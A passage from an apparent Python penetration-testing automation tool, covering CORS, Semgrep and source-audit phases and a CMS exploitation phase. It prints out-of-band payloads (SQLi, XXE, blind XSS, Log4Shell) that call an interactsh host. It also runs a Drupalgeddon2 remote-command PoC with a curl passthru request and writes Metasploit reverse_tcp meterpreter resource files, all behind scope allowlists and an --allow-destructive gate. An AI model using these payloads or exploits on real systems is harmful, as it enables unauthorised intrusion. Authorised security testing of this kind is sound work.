        try:
            with open(scope_coverage, encoding="utf-8") as cf:
                coverage = json.load(cf)
            blocked_count = len(coverage["blocked"])
            error_count = len(coverage["errors"])
            if blocked_count or error_count:
                cors_partial = True
                _mark_degraded("cors", f"exact scope: {blocked_count} Origin requests blocked and {error_count} failed; see {scope_coverage}")
        except (OSError, ValueError, KeyError, TypeError):
            cors_partial = True
            _mark_degraded("cors", "scoped CORS coverage unavailable; generated check did not complete")

    if os.path.exists(cors_out):
        # Count only credentialed-reflection findings as vulnerabilities; benign
        # public wildcards (CORS-INFO) are informational, not CRITICAL.
        vuln_count = 0
        info_count = 0
        for ln in open(cors_out):
            ln = ln.strip()
            if not ln:
                continue
            if ln.startswith("CORS-INFO"):
                info_count += 1
            else:
                vuln_count += 1
        if vuln_count:
            log("crit", f"CORS: {vuln_count} reflection vulnerabilities → {cors_out}")
        elif info_count:
            log("info", f"CORS: {info_count} wildcard (no-creds) endpoint(s) [informational] → {cors_out}")
        elif not cors_partial:
            log("ok", "CORS: No misconfigurations found")
    # audit-fix (finding 6): if a positive CORS_MAX_URLS capped the surface,
    # surface the skipped count rather than passing the phase silently.
    try:
        _cors_total = sum(1 for _l in open(live_file) if _l.strip())
    except OSError:
        _cors_total = 0
    _cors_skipped = 0
    if CORS_MAX_URLS > 0 and _cors_total > CORS_MAX_URLS:
        _cors_skipped = _cors_total - CORS_MAX_URLS
        _mark_degraded("cors", f"URL surface capped: tested {CORS_MAX_URLS} of {_cors_total}")
    _brain_phase_complete(
        "CORS CHECK",
        ok and not cors_partial,
        detail=f"target={domain} live_urls={_cors_total} cors_skipped={_cors_skipped}",
        artifacts={"cors": cors_dir},
    )
    return (ok and not cors_partial) if scope_locked else True


# ── NEW: Semgrep static analysis ───────────────────────────────────────────────
def run_semgrep(source_dir: str, domain: str = "unknown") -> bool:
    """
    Run Semgrep security ruleset on a source code directory.
    """
    log("phase", f"SEMGREP: {source_dir}")
    if not os.path.isdir(source_dir):
        log("err", f"Source directory not found: {source_dir}")
        return False

    if not _which("semgrep"):
        log("warn", "semgrep not installed — pip3 install semgrep")
        return False

    out_dir = os.path.join(_resolve_findings_dir(domain, create=True), "semgrep")
    os.makedirs(out_dir, exist_ok=True)
    json_out = os.path.join(out_dir, "semgrep_results.json")
    txt_out  = os.path.join(out_dir, "semgrep_summary.txt")
    if _brain and _brain.enabled:
        _brain.phase_start("SEMGREP", f"target={domain} source={source_dir}")

    log("info", "Running semgrep security-audit ruleset...")
    ok, out = run_cmd(
        f'semgrep --config=p/security-audit "{source_dir}" '
        f'--json -o "{json_out}" --quiet 2>&1',
        timeout=SEMGREP_TIMEOUT,
        watch_file=out_dir,
        watch_phase="SEMGREP"
    )
    # Summary
    if os.path.exists(json_out):
        try:
            data = json.load(open(json_out))
            results = data.get("results", [])
            by_sev = {}
            for r in results:
                sev = r.get("extra", {}).get("severity", "INFO")
                by_sev[sev] = by_sev.get(sev, 0) + 1
            summary = "\n".join(f"  {k}: {v}" for k, v in sorted(by_sev.items()))
            with open(txt_out, "w") as f:
                f.write(f"Semgrep results for {source_dir}\n{summary}\n\nRaw: {json_out}\n")
            print(f"\n{BOLD}Semgrep findings:{NC}")
            for sev, count in sorted(by_sev.items()):
                colour = RED if sev == "ERROR" else YELLOW if sev == "WARNING" else CYAN
                print(f"  {colour}{sev}: {count}{NC}")
            log("ok", f"Semgrep complete → {json_out}")
        except Exception as e:
            log("warn", f"Semgrep JSON parse error: {e}")
    else:
        log("warn", "Semgrep produced no output")

    _brain_phase_complete(
        "SEMGREP",
        ok,
        detail=f"target={domain} source={source_dir}",
        artifacts={"semgrep": out_dir},
    )
    return True


def run_source_audit(source_dir: str, domain: str = "unknown") -> bool:
    """Run deterministic source-audit rules and write normal findings files."""
    log("phase", f"SOURCE AUDIT: {source_dir}")
    if not os.path.isdir(source_dir):
        log("err", f"Source directory not found: {source_dir}")
        return False

    try:
        import source_audit
    except Exception as exc:
        log("err", f"source_audit.py not available: {exc}")
        return False

    findings_dir = _resolve_findings_dir(domain, create=True)
    try:
        findings = source_audit.scan_source_tree(source_dir)
        counts = source_audit.write_findings(findings, findings_dir, source_dir)
    except Exception as exc:
        log("err", f"Source audit failed: {exc}")
        _brain_phase_complete(
            "SOURCE AUDIT",
            False,
            detail=f"target={domain} source={source_dir} error={exc}",
        )
        return False

    summary = ", ".join(f"{key}={counts[key]}" for key in sorted(counts)) or "0 findings"
    log("ok" if findings else "info", f"Source audit complete -> {findings_dir} ({summary})")
    _brain_phase_complete(
        "SOURCE AUDIT",
        True,
        detail=f"target={domain} source={source_dir} findings={len(findings)}",
        artifacts={"source_audit": os.path.join(findings_dir, "manual_review", "source_audit.json")},
    )
    return True


# ── NEW: OOB Setup ─────────────────────────────────────────────────────────────
def run_oob_setup() -> None:
    """Show interactsh session token for use in OOB tests."""
    log("phase", "OOB SETUP (interactsh)")
    isc = _tool_bin("interactsh-client")
    if not _which(isc):
        log("err", "interactsh-client not found")
        log("info", "Install: go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest")
        return

    print(f"""
{BOLD}{'─'*55}
  Out-of-Band (OOB) Testing Setup
{'─'*55}{NC}

{CYAN}interactsh-client{NC} is installed at: {isc}

{BOLD}Start a listener (in a separate terminal):{NC}
  {CYAN}{isc} -v{NC}

  → This gives you a unique URL like:
    {YELLOW}https://abc123def.interact.sh{NC}

{BOLD}Use your interactsh URL in:{NC}
  SQLi OOB:   ' AND LOAD_FILE(CONCAT('\\\\\\\\',VERSION(),'.',YOUR_TOKEN.interact.sh,'\\\\a'))--
  SSRF:        https://YOUR_TOKEN.interact.sh/ssrf-test
  XXE:         <!DOCTYPE x [<!ENTITY oob SYSTEM "http://YOUR_TOKEN.interact.sh/xxe">]>
  Blind XSS:  <script src=//YOUR_TOKEN.interact.sh/xss></script>
  Log4Shell:  ${{jndi:ldap://YOUR_TOKEN.interact.sh/a}}

{BOLD}Alternatives (no install required):{NC}
  {YELLOW}webhook.site{NC}    → https://webhook.site  (HTTP callbacks)
  {YELLOW}canarytokens.org{NC} → https://canarytokens.org  (URL, DNS, PDF, Word tokens)
  {YELLOW}interactsh app{NC}  → https://app.interactsh.com  (web UI)

{BOLD}{'─'*55}{NC}
""")


# ── Metasploit helpers ──────────────────────────────────────────────────────────
def _get_lhost() -> str:
    """Auto-detect local IP for Metasploit LHOST (macOS + Linux)."""
    import platform, socket
    if platform.system() == "Darwin":
        for iface in ("en0", "en1", "en2", "utun0", "eth0"):
            ok, out = run_cmd(f"ipconfig getifaddr {iface} 2>/dev/null", timeout=5)
            if ok and out.strip() and "." in out.strip():
                return out.strip()
    # Linux / fallback
    ok, out = run_cmd("hostname -I 2>/dev/null | awk '{print $1}'", timeout=5)
    if ok and out.strip() and "." in out.strip():
        return out.strip()
    # Socket trick — picks interface used to reach internet
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _msf_live_allowed(allow_destructive: bool) -> tuple[bool, str]:
    """Single decision site: may run_msf fire a LIVE exploit?

    Fail-closed. Live msfconsole/meterpreter reverse_tcp staging runs ONLY when the
    operator passed --allow-destructive AND has not forced MSF_DRYRUN. Absent the
    flag we only ever write the .rc artifact — no reverse shell is staged. This
    inverts the old env-only gate (MSF_DRYRUN was fail-OPEN: unset => live)."""
    if not allow_destructive:
        return (False, "live exploit gated behind --allow-destructive")
    if os.environ.get("MSF_DRYRUN", "").strip().lower() in ("1", "true", "yes"):
        return (False, "MSF_DRYRUN override set — dry-run despite --allow-destructive")
    return (True, "")


def run_msf(rc_path: str, label: str = "", timeout: int = 360,
            allow_destructive: bool = False) -> bool:
    """
    Execute a Metasploit resource file non-interactively.
      • Auto-detects and patches LHOST into the .rc file
      • Spools msfconsole output to <rc_path>_output.txt
      • Detects: session opened / meterpreter / shell
      • Returns True if a session was obtained

    FAIL-CLOSED: a live `exploit` fires only when ``allow_destructive`` is True
    (from --allow-destructive). Otherwise this writes the inspect-ready _auto.rc
    and returns False — no meterpreter session is ever staged silently.
    """
    msf_bin = shutil.which("msfconsole")
    if not msf_bin:
        log("warn", "msfconsole not installed — skipping auto-exploit")
        return False

    lhost   = _get_lhost()
    auto_rc = rc_path.replace(".rc", "_auto.rc")
    log_path = rc_path.replace(".rc", "_output.txt")

    # Always write the inspect-ready _auto.rc first (LHOST patched, spool + clean
    # exit) so even a fail-closed dry-run leaves an artifact the operator can run.
    try:
        with open(rc_path) as fh:
            rc_content = fh.read()
        rc_content = rc_content.replace("YOUR_IP", lhost)
        rc_content = f"spool {log_path}\n" + rc_content + "\nexit -y\n"
        with open(auto_rc, "w") as fh:
            fh.write(rc_content)
    except Exception as e:
        log("err", f"Failed to patch .rc file: {e}")
        return False

    # FAIL-CLOSED destructive gate (single decision site). MSF_DRYRUN remains a
    # belt-and-suspenders override, NOT the primary gate.
    _live, _why = _msf_live_allowed(allow_destructive)
    if not _live:
        log("warn", f"DRY-RUN [{label or 'msf'}]: {_why}. Wrote {os.path.basename(auto_rc)} "
                    f"for manual review — no meterpreter session staged.")
        return False

    lbl = f" [{label}]" if label else ""
    log("info", f"msfconsole{lbl}: LHOST={lhost} — running {os.path.basename(auto_rc)}")
    log("info", "  Loading Metasploit framework (60-120s)...")
    phase_name = f"MSF {label}".strip()
    if _brain and _brain.enabled:
        _brain.phase_start(phase_name, os.path.basename(auto_rc))
    run_live(
        f'"{msf_bin}" -q -r "{auto_rc}"',
        timeout=timeout,
        watch_file=log_path,
        watch_phase=phase_name,
        watch_interval=30,
        watch_max_stale=WATCHDOG_MSF_IDLE,
    )

    # Parse spool log for session
    session_opened = False
    if os.path.exists(log_path):
        try:
            msf_out = open(log_path).read().lower()
        except Exception:
            msf_out = ""
        if any(kw in msf_out for kw in (
            "meterpreter session", "command shell session",
            "session opened", "session 1 opened", "shell session"
        )):
            session_opened = True
            log("crit", f"METERPRETER SESSION OPENED{lbl} — see {log_path}")
        elif "exploit completed" in msf_out:
            log("ok",   f"Exploit completed (no session) — see {log_path}")
        elif any(kw in msf_out for kw in ("exploit failed", "no session was created", "failure")):
            log("info", f"Exploit failed/no session — see {log_path}")
        else:
            log("info", f"MSF run complete — review {log_path}")
    _brain_phase_complete(
        phase_name,
        session_opened,
        detail=f"resource={os.path.basename(auto_rc)} session_opened={session_opened}",
        artifacts={"msf_log": log_path},
    )
    return session_opened


# ── NEW: CMS Exploit (Drupal/WordPress) ────────────────────────────────────────
def run_cms_exploit(domain: str, allow_destructive: bool = False) -> bool:
    """
    CMS detection + exploitation PoC:
    1. whatweb fingerprinting on live hosts
    2. nuclei CMS-specific CVE templates
    3. nuclei Drupal templates on detected Drupal hosts (replaces droopescan — Python 3.14 compat)
    4. drupalgeddon2.py PoC (CVE-2018-7600) — RCE verification
    5. WordPress user enum + REST API leak
    6. Auto-generate Metasploit .rc files
    """
    log("phase", f"CMS EXPLOIT: {domain}")
    recon_dir   = _resolve_recon_dir(domain)
    findings_dir = _resolve_findings_dir(domain, create=True)
    exploit_dir = os.path.join(findings_dir, "exploits")
    msf_dir     = os.path.join(findings_dir, "metasploit")
    os.makedirs(exploit_dir, exist_ok=True)
    os.makedirs(msf_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("CMS EXPLOIT", f"target={domain}")

    live_file    = os.path.join(recon_dir, "live", "httpx_full.txt")
    live_urls    = os.path.join(recon_dir, "live", "urls.txt")
    attack_surface_file = os.path.join(recon_dir, "priority", "attack_surface.json")
    whatweb_bin  = _tool_bin("whatweb")
    drupal_poc   = _tool_bin("drupalgeddon2")
    nuclei_bin   = _tool_bin("nuclei")
    from nuclei_scope import nuclei_scope_flags, record_nuclei_coverage
    nuclei_guard = "".join(" " + flag for flag in nuclei_scope_flags(recon_dir)) + _nuclei_rate_flags()

    if not os.path.isfile(live_file):
        log("warn", "No httpx_full.txt — run recon first")
        _brain_phase_complete("CMS EXPLOIT", False, detail=f"target={domain} missing httpx_full.txt")
        return False

    # A persisted allowlist applies to every CMS input and every redirect hop.
    # An empty/unreadable file is still a scope lock, never permission to widen it.
    from scope_checker import _load_allow_file
    from scoped_http import allows as _scope_allows
    scope_file = os.environ.get("SCOPE_ALLOW_FILE") or os.path.join(recon_dir, "scope", "allow.txt")
    scope_locked = bool(os.environ.get("SCOPE_ALLOW_FILE")) or os.path.exists(scope_file)
    allowed = _load_allow_file(scope_file) if scope_locked else None
    if scope_locked and not allowed:
        _mark_degraded("cms_exploit", "exact-host allowlist missing/empty — CMS probes not started")
        return False

    def cms_get(url: str, fallback: str, *, timeout=10, max_redirects=3,
                max_body=300_000, include_headers=False, status_marker=False) -> str:
        if not scope_locked:
            return fallback
        argv = [sys.executable, os.path.join(SCRIPT_DIR, "scoped_http.py"),
                "--allow-file", scope_file, "--timeout", str(timeout),
                "--max-redirects", str(max_redirects), "--max-body", str(max_body),
                "--blocked-log", os.path.join(findings_dir, "manual_review", "off_scope_redirects.jsonl")]
        if include_headers:
            argv.append("--include-headers")
        if status_marker:
            argv.append("--status-marker")
        return shlex.join(argv + [url])

    if scope_locked:
        # Pass a filtered copy to external tools; keep the original recon evidence.
        cms_targets = os.path.join(exploit_dir, "scoped_live_urls.txt")
        with open(cms_targets, "w") as output:
            source = live_urls if os.path.isfile(live_urls) else live_file
            with open(source, errors="ignore") as inputs:
                for line in inputs:
                    candidate = line.split()[0] if line.strip() else ""
                    if _scope_allows(candidate, allowed):
                        output.write(candidate + "\n")
        live_urls = cms_targets

    # ── Step 1: whatweb fingerprinting ──
    # v9.23 — the old form `... | xargs -I{} whatweb --color=never {} 2>/dev/null
    # | tee` silently produced a 0-byte file: ALL stderr was discarded, and whatweb
    # 0.6.3 CRASHES on HTTPS under Ruby 3.4+/4.x ("can't modify frozen Hash"), so
    # every https target failed invisibly. Now: run per-URL, keep stderr in a log,
    # and fall back to the (reliable) httpx tech tags so the fingerprint file is
    # never silently empty and downstream CMS detection still has data.
    whatweb_out = os.path.join(exploit_dir, "whatweb.txt")
    whatweb_err = os.path.join(exploit_dir, "whatweb_errors.log")
    if _which(whatweb_bin):
        log("info", "whatweb: fingerprinting live hosts...")
        open(whatweb_out, "w").close()
        open(whatweb_err, "w").close()
        targets = []
        if os.path.isfile(live_urls):
            with open(live_urls, errors="ignore") as fh:
                # No [:50] cap: live/urls.txt holds one URL per live host, so a
                # cap would silently drop hosts 51+ from fingerprinting with no
                # marker. The per-URL 70s timeout already bounds total runtime.
                targets = [u.strip() for u in fh
                           if u.strip().startswith(("http://", "https://"))]
        for url in targets:
            # Shell-injection hardening (audit-fix): `url` is sourced from
            # gau/wayback/katana archives (recon.sh) and is attacker-
            # influenceable. Double-quoting does NOT neutralise $(...)/backticks
            # — the shell still expands command substitution inside "...". The
            # value is pre-substituted into shell SOURCE here, so shlex.quote it
            # (the jsluice/secretfinder loops are safe because they read the URL
            # via shell `read` into "$url", which is never re-parsed).
            run_cmd(
                f'{whatweb_bin} -a1 --color=never --follow-redirect={"never" if scope_locked else "always"} '
                f'--max-redirects=3 --open-timeout=25 --read-timeout=25 '
                f'{shlex.quote(url)} >> {shlex.quote(whatweb_out)} 2>> {shlex.quote(whatweb_err)}',
                timeout=70,
                watch_file=exploit_dir,
                watch_phase="CMS EXPLOIT"
            )
        wc = (sum(1 for _ in open(whatweb_out, errors="ignore") if _.strip())
              if os.path.exists(whatweb_out) else 0)
        if wc == 0:
            note = ""
            if os.path.exists(whatweb_err) and os.path.getsize(whatweb_err):
                err_head = open(whatweb_err, errors="ignore").readline().strip()
                if "frozen Hash" in err_head:
                    note = (" (whatweb 0.6.3 incompatible with Ruby 3.4+/4.x on HTTPS — "
                            "pin ruby<=3.3 or upgrade whatweb)")
            # Fall back to httpx tech tags so the fingerprint is not lost.
            if os.path.exists(live_file):
                with open(whatweb_out, "a") as wf, open(live_file, errors="ignore") as lf:
                    for line in lf:
                        if line.strip():
                            wf.write(f"# fallback(httpx): {line.strip()}\n")
            log("warn", f"whatweb produced no output{note}; "
                        f"using httpx tech tags (see {whatweb_err})")
        else:
            log("ok", f"whatweb: {wc} host line(s) → {whatweb_out}")
    else:
        log("warn", "whatweb not installed — skipping fingerprint step")

    # ── Step 2: nuclei CMS CVE templates ──
    nuclei_cms_out = os.path.join(exploit_dir, "nuclei_cms.txt")
    if _which(nuclei_bin):
        log("info", "nuclei: running CMS CVE templates...")
        nuclei_targets = live_urls if os.path.isfile(live_urls) else live_file
        nuclei_ok, _ = run_cmd(
            f'{nuclei_bin} -l "{nuclei_targets}" -tags drupal,wordpress,joomla,cms '
            f'-severity critical,high,medium -silent -o "{nuclei_cms_out}"{nuclei_guard} 2>/dev/null',
            timeout=int(os.environ.get("VIK_CMS_NUCLEI_TIMEOUT", "900")),
            watch_file=exploit_dir,
            watch_phase="CMS EXPLOIT"
        )
        record_nuclei_coverage(recon_dir, exit_code=0 if nuclei_ok else 1)
        if os.path.exists(nuclei_cms_out):
            count = sum(1 for _ in open(nuclei_cms_out) if _.strip())
            log("ok" if count == 0 else "crit", f"nuclei CMS: {count} findings → {nuclei_cms_out}")
    else:
        log("warn", "nuclei not installed")

    # ── Step 3: Detect Drupal hosts ──
    def remember_host(store: dict[str, str], candidate: str) -> None:
        candidate = (candidate or "").strip()
        if scope_locked and not _scope_allows(candidate, allowed):
            return
        if not candidate.startswith(("http://", "https://")):
            return
        parsed = urlsplit(candidate)
        if not parsed.scheme or not parsed.netloc:
            return
        base = f"{parsed.scheme}://{parsed.netloc.lower()}"
        key = parsed.netloc.lower()
        existing = store.get(key)
        if existing is None or (existing.startswith("http://") and base.startswith("https://")):
            store[key] = base

    drupal_hosts_map: dict[str, str] = {}
    drupal_host_meta: dict[str, dict] = {}
    attack_surface = _load_json(attack_surface_file, {})
    for host in attack_surface.get("top_hosts", []):
        if "drupal" in {tech.lower() for tech in host.get("tech_matches", [])}:
            remember_host(drupal_hosts_map, host.get("url", ""))
            url = (host.get("url") or "").strip()
            if url.startswith(("http://", "https://")):
                parsed = urlsplit(url)
                base = f"{parsed.scheme}://{parsed.netloc.lower()}"
                drupal_host_meta[base] = host

    for source_file in (
        os.path.join(recon_dir, "urls", "js_files.txt"),
        os.path.join(recon_dir, "urls", "with_params.txt"),
    ):
        if not os.path.isfile(source_file):
            continue
        with open(source_file, errors="ignore") as fh:
            for line in fh:
                lower = line.lower()
                # v9.23 — dropped "/user/login": it is a generic path present on
                # countless non-Drupal apps and was a single weak signal. The
                # /misc/drupal.js|ajax.js|progress.js paths are Drupal-specific.
                if any(marker in lower for marker in (
                    "/misc/drupal.js", "/misc/ajax.js?v=", "/misc/progress.js?v=",
                )):
                    remember_host(drupal_hosts_map, line.strip())

    for f in (whatweb_out, live_file):
        if os.path.exists(f):
            for line in open(f):
                if "drupal" in line.lower():
                    parts = line.split()
                    if parts:
                        remember_host(drupal_hosts_map, parts[0].strip())
            if drupal_hosts_map:
                break

    drupal_hosts = list(drupal_hosts_map.values())
    if not drupal_hosts:
        # Fallback: grep httpx_full.txt for Drupal tech detection
        ok, out = run_cmd(
            f'grep -i "drupal" "{live_file}" | awk \'{{print $1}}\' | sort -u',
            timeout=10
        )
        if out.strip():
            for host in out.strip().splitlines():
                remember_host(drupal_hosts_map, host.strip())

    if not drupal_hosts_map and os.path.isfile(live_urls):
        # v9.23 — CONTENT-verified probe. The old version accepted 200/301/302/403
        # on /misc/drupal.js, /user/login or /CHANGELOG.txt as proof of Drupal. An
        # nginx http->https 301 fires on EVERY path, so it misclassified plain
        # PHP/nginx hosts (e.g. http://clientc.com/user/login -> 301) as
        # Drupal. Now require a real HTTP 200 whose BODY contains "drupal" on a
        # Drupal-specific file — a redirect, 403, or SPA catch-all no longer counts.
        for host in open(live_urls, errors="ignore"):
            host = host.strip().rstrip("/")
            if not host.startswith(("http://", "https://")):
                continue
            for path in ("/misc/drupal.js", "/core/misc/drupal.js",
                         "/CHANGELOG.txt", "/core/CHANGELOG.txt"):
                ok, body = run_cmd(
                    cms_get(f"{host}{path}",
                            f'curl -sk -L --max-redirs 3 --max-time 8 '
                            f'-w "\\nHTTP_STATUS:%{{http_code}}" {shlex.quote(host + path)}',
                            timeout=8, status_marker=True),
                    timeout=12
                )
                if not ok or not body:
                    continue
                m = re.search(r"HTTP_STATUS:(\d+)\s*$", body)
                status = m.group(1) if m else ""
                content = body[:m.start()] if m else body
                if status == "200" and "drupal" in content.lower():
                    remember_host(drupal_hosts_map, host)
                    break

    drupal_hosts = list(drupal_hosts_map.values())

    if drupal_hosts:
        log("crit", f"Drupal detected on {len(drupal_hosts)} host(s): {drupal_hosts}")
        # audit-fix (finding 7): the nuclei/drupalgeddon2 loops below cap at the
        # first 5 hosts. Surface the true total + a degradation so coverage isn't
        # silently under-reported when more than 5 Drupal hosts are in scope.
        if len(drupal_hosts) > 5:
            log("warn", f"Drupal exploit caps: testing first 5 of {len(drupal_hosts)} host(s) "
                        f"({len(drupal_hosts) - 5} not exploited)")
            _mark_degraded("drupal", f"CMS exploit capped: tested 5 of {len(drupal_hosts)} hosts")

        # ── Step 3a: nuclei Drupal templates (replaces droopescan; works on Python 3.14) ──
        nuclei_bin = _tool_bin("nuclei")
        if _which(nuclei_bin):
            for host in drupal_hosts[:5]:
                safe = host.replace("://", "_").replace("/", "_").replace(":", "_")
                droop_out = os.path.join(exploit_dir, f"drupal_nuclei_{safe}.txt")
                log("info", f"nuclei (drupal templates): {host}")
                ok, out = run_cmd(
                    f'{nuclei_bin} -u "{host}" -tags drupal,cms '
                    f'-severity medium,high,critical -silent -o "{droop_out}"{nuclei_guard}',
                    timeout=int(os.environ.get("VIK_CMS_HOST_TIMEOUT", "600")),
                    watch_file=exploit_dir,
                    watch_phase="CMS EXPLOIT"
                )
                record_nuclei_coverage(recon_dir, exit_code=0 if ok else 1)
                print(out[:2000])
        else:
            log("warn", "nuclei not installed — skipping Drupal template scan")

        # ── Step 3b: drupalgeddon2 PoC (CVE-2018-7600) ──
        if os.path.isfile(drupal_poc) and os.access(drupal_poc, os.R_OK):
            for host in drupal_hosts[:5]:
                host_meta = drupal_host_meta.get(host, {})
                version_hints = [v for v in host_meta.get("version_hints", []) if v.lower().startswith("drupal ")]
                vulnerable_versions = [
                    v.split(" ", 1)[1]
                    for v in version_hints
                    if _is_vulnerable_drupal_version(v.split(" ", 1)[1])
                ]
                safe = host.replace("://", "_").replace("/", "_").replace(":", "_")
                poc_out = os.path.join(exploit_dir, f"drupalgeddon2_{safe}.txt")
                if not vulnerable_versions:
                    log("info", f"Skipping standalone Drupalgeddon2 PoC on {host} — no vulnerable Drupal version evidence yet")
                    continue
                if allow_destructive:
                    log("crit", f"Testing CVE-2018-7600 on {host} (version hint: {', '.join(vulnerable_versions)})...")
                    cmds = ["id", "uname -a", "hostname", "cat /etc/issue"]
                    results_text = f"# Drupalgeddon2 PoC — {host}\n"
                    for cmd in cmds:
                        ok, out = run_cmd(
                            f'python3 "{drupal_poc}" "{host}" -c "{cmd}" 2>&1',
                            timeout=30
                        )
                        results_text += f"\n## {cmd}\n{out}\n"
                        # Gate the verdict on actual command-output evidence, not
                        # mere non-empty stdout (the PoC merges banners / "[*] ..."
                        # status / "not vulnerable" lines into stdout via 2>&1).
                        # The `id` command yields a deterministic `uid=N(` signature —
                        # mirror the Tomcat CVE-2017-12615 `"uid=" in exec_out` gate.
                        if ok and cmd == "id" and re.search(r"uid=\d+\(", out):
                            log("crit", f"RCE CONFIRMED on {host}: {cmd} → {out[:80]}")
                            # Also emit a reporter-ingestible artifact under rce/. The
                            # exploits/ dir is treated as meta and IGNORED by reporter.py,
                            # so a confirmed RCE would otherwise never reach the report.
                            rce_dir = os.path.join(findings_dir, "rce")
                            os.makedirs(rce_dir, exist_ok=True)
                            with open(os.path.join(rce_dir, f"RCE_CONFIRMED_drupalgeddon2_{safe}.txt"), "w") as rf:
                                rf.write(f"[RCE-POC] RCE CONFIRMED — CVE-2018-7600 Drupalgeddon2 on "
                                         f"{host} | cmd `id` → {out.strip()[:200]}\n")
                    with open(poc_out, "w") as f:
                        f.write(results_text)
                    log("ok", f"Drupalgeddon2 results → {poc_out}")

                    # curl fallback for one-liner verification
                    curl_poc = os.path.join(exploit_dir, f"drupal_curl_poc_{safe}.txt")
                    run_cmd(
                        f'curl -sk "{host}/?q=user/password&name[%23post_render][]=passthru'
                        f'&name[%23type]=markup&name[%23markup]=id" '
                        f'-d "form_build_id=form-pFx6QSRoFjBBlOeHgzSrNe8BEVGfJyJjCk7jFiMQ" 2>&1 | tee "{curl_poc}"',
                        timeout=15
                    )
                else:
                    note = (
                        f"{host} has vulnerable-version evidence ({', '.join(vulnerable_versions)}), "
                        "but the standalone Drupalgeddon2 command and POST fallback were not run. "
                        "They require --allow-destructive and explicit authorization."
                    )
                    manual_path = os.path.join(
                        exploit_dir, "drupalgeddon2_manual_review.txt"
                    )
                    with open(manual_path, "a", encoding="utf-8") as manual:
                        manual.write(note + "\n")
                    _mark_degraded("cms_exploit", note)
                    log("warn", f"Drupalgeddon2 live PoC skipped: {host}")

                # ── Generate + auto-run Metasploit .rc files ──────────────────
                proto      = "true" if host.startswith("https") else "false"
                port       = "443" if host.startswith("https") else "80"
                host_clean = host.replace("https://", "").replace("http://", "").rstrip("/")

                # CVE-2018-7600 — Drupalgeddon 2 (unauthenticated RCE, Drupal 6/7/8)
                rc2 = os.path.join(msf_dir, f"drupalgeddon2_{safe}.rc")
                with open(rc2, "w") as f:
                    f.write(f"""use exploit/unix/webapp/drupal_drupalgeddon2
set RHOSTS {host_clean}
set RPORT {port}
set SSL {proto}
set TARGETURI /
set LHOST YOUR_IP
set LPORT 4444
set PAYLOAD php/meterpreter/reverse_tcp
check
""")
                log("ok", f"MSF .rc (CVE-2018-7600) → {rc2}")
                run_msf(rc2, label="CVE-2018-7600 Drupalgeddon2", allow_destructive=allow_destructive)

                log("info", "Skipping Metasploit Drupalgeddon3 resource generation — no stock module is installed for CVE-2018-7602")

                # CVE-2014-3704 — Drupalgeddon 1 (SQLi → session hijack, Drupal 7 < 7.32)
                rc1 = os.path.join(msf_dir, f"drupalgeddon1_sqli_{safe}.rc")
                with open(rc1, "w") as f:
                    f.write(f"""use exploit/multi/http/drupal_drupageddon
set RHOSTS {host_clean}
set RPORT {port}
set SSL {proto}
set TARGETURI /
set LHOST YOUR_IP
set LPORT 4446
set PAYLOAD php/meterpreter/reverse_tcp
check
""")
                log("ok", f"MSF .rc (CVE-2014-3704) → {rc1}")
                run_msf(rc1, label="CVE-2014-3704 Drupalgeddon1 SQLi", allow_destructive=allow_destructive)
        else:
            log("warn", f"drupalgeddon2.py not found at {drupal_poc}")
            log("info", f'Install: mkdir -p "{REPO_TOOLS_DIR}" && curl -sL https://raw.githubusercontent.com/pimps/CVE-2018-7600/master/drupa7-CVE-2018-7600.py -o "{REPO_TOOLS_DIR}/drupalgeddon2.py"')

    # ── Step 4: WordPress detection ──
    wp_hosts_map: dict[str, str] = {}
    for host in attack_surface.get("top_hosts", []):
        techs = {tech.lower() for tech in host.get("tech_matches", [])}
        if "wordpress" in techs:
            remember_host(wp_hosts_map, host.get("url", ""))

    for f in (whatweb_out, live_file):
        if os.path.exists(f):
            for line in open(f):
                if "wordpress" in line.lower() or "wp-content" in line.lower():
                    parts = line.split()
                    if parts:
                        remember_host(wp_hosts_map, parts[0].strip())
            if wp_hosts_map:
                break
    wp_hosts = list(wp_hosts_map.values())
    if not wp_hosts:
        ok, out = run_cmd(
            f'grep -iE "wordpress|wp-content|wp-json" "{live_file}" | awk \'{{print $1}}\' | sort -u',
            timeout=10
        )
        if out.strip():
            for host in out.strip().splitlines():
                remember_host(wp_hosts_map, host.strip())
    wp_hosts = list(wp_hosts_map.values())

    # Live-verify WordPress hosts before running recon — historical GAU URLs
    # can trigger WP detection for sites that have since migrated away from WordPress.
    #
    # v9.2.0 (P1-6) — tightened the gate to require *body content* proof of
    # WordPress, not just a 200/401/403 status code. The previous version
    # promoted any non-404 response on /wp-login.php to "WordPress confirmed",
    # which was the bug behind the noisy `wp_admin_shell_upload`
    # auto-Metasploit run on clienta.com (Cloudflare/IIS fronting an
    # ASP.NET site that returns 200 with a generic page on /wp-login.php).
    #
    # Confirmation now requires either:
    #   • /wp-login.php body containing wp-content/wp-includes/wordpress, OR
    #   • /wp-json/wp/v2/ body containing valid WP REST namespace (`namespace`
    #     or `routes` key), OR
    #   • whatweb fingerprint already in the per-host tech_matches AND a 200
    #     on a wp-* path.
    # audit-fix (finding 7): the ``[:5]`` cap dropped WordPress candidate hosts
    # before they were even body-confirmed — log the true total and mark the
    # dropped hosts so coverage isn't silently under-reported.
    if len(wp_hosts) > 5:
        log("warn", f"WordPress fingerprint on {len(wp_hosts)} host(s) — confirming first 5 "
                    f"({len(wp_hosts) - 5} not probed)")
        _mark_degraded("wordpress", f"confirm capped: probed 5 of {len(wp_hosts)} fingerprinted hosts")
    confirmed_wp_hosts = []
    for host in wp_hosts[:5]:
        confirmed = False
        # Probe 1: wp-login.php must return WP markers in body
        ok_p, body = run_cmd(
            cms_get(f"{host}/wp-login.php",
                    f'curl -sk -L --max-time 10 --max-redirs 2 {shlex.quote(host + "/wp-login.php")} 2>/dev/null | head -c 4000',
                    max_redirects=2, max_body=4000),
            timeout=14
        )
        body_l = (body or "").lower()
        if ok_p and any(marker in body_l for marker in ("wp-content", "wp-includes", "wordpress", "wp-submit")):
            confirmed_wp_hosts.append(host)
            log("crit", f"WordPress confirmed live at {host} (body markers on /wp-login.php)")
            confirmed = True
        if not confirmed:
            # Probe 2: wp-json must return a real WP REST namespace
            ok_p, body = run_cmd(
                cms_get(f"{host}/wp-json/wp/v2/",
